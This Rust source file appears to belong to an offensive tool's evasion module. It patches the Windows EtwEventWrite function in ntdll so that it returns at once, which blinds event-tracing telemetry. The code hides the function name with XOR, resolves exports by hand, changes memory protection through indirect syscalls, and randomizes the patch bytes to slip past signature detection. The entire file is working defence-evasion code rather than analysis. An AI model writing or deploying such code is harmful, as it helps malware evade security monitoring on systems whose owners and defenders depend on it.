use crate::evasion::{api, syscalls};
use windows_sys::Win32::System::Memory::PAGE_EXECUTE_READWRITE;
use rand::Rng;

pub fn patch_etw() -> bool {
    unsafe {
        let h_ntdll = api::get_ntdll_base();
        if h_ntdll.is_null() { return false; }

        let etw_name = crate::xor_str!("EtwEventWrite", 0xA1).decrypt(0xA1);
        let etw_ptr = api::get_proc_address_manual(h_ntdll, &etw_name);
        if etw_ptr.is_none() { 
            crate::trace("[!] ETW Patch failed: EtwEventWrite not found.");
            return false; 
        }

        let address = etw_ptr.unwrap() as *mut u8;
        let patch = generate_dynamic_etw_patch();
        let mut size = patch.len();

        let mut old_protect = 0;
        let status = syscalls::indirect_syscall_protect(&mut (address as usize), &mut size, PAGE_EXECUTE_READWRITE, &mut old_protect);
        
        if status != 0 { 
            crate::trace(&format!("[!] ETW Patch failed: indirect VirtualProtect returned {}", status));
            return false; 
        }

        std::ptr::copy_nonoverlapping(patch.as_ptr(), address, size);
        crate::trace("[+] ETW Patch applied successfully.");
        
        shortcut_protect(address, size, old_protect);
        true
    }
}

unsafe fn shortcut_protect(addr: *mut u8, mut size: usize, prot: u32) {
    let mut old = 0;
    let _ = syscalls::indirect_syscall_protect(&mut (addr as usize), &mut size, prot, &mut old);
}

fn generate_dynamic_etw_patch() -> Vec<u8> {
    let mut rng = rand::thread_rng();
    let mut patch = Vec::new();
    
    // Add randomized garbage instructions
    let junk_count = rng.gen_range(3..8);
    for _ in 0..junk_count {
        match rng.gen_range(0..4) {
            0 => patch.push(0x90), // nop
            1 => patch.extend_from_slice(&[0x48, 0x89, 0xC0]), // mov rax, rax
            2 => patch.push(0x40), // rex
            3 => patch.push(0x90),
            _ => unreachable!(),
        }
    }
    
    // Core payload: ret (terminates the function early)
    patch.push(0xC3);
    
    // Trailing garbage
    let trailing_count = rng.gen_range(2..5);
    for _ in 0..trailing_count {
        patch.push(0x90);
    }
    
    patch
}
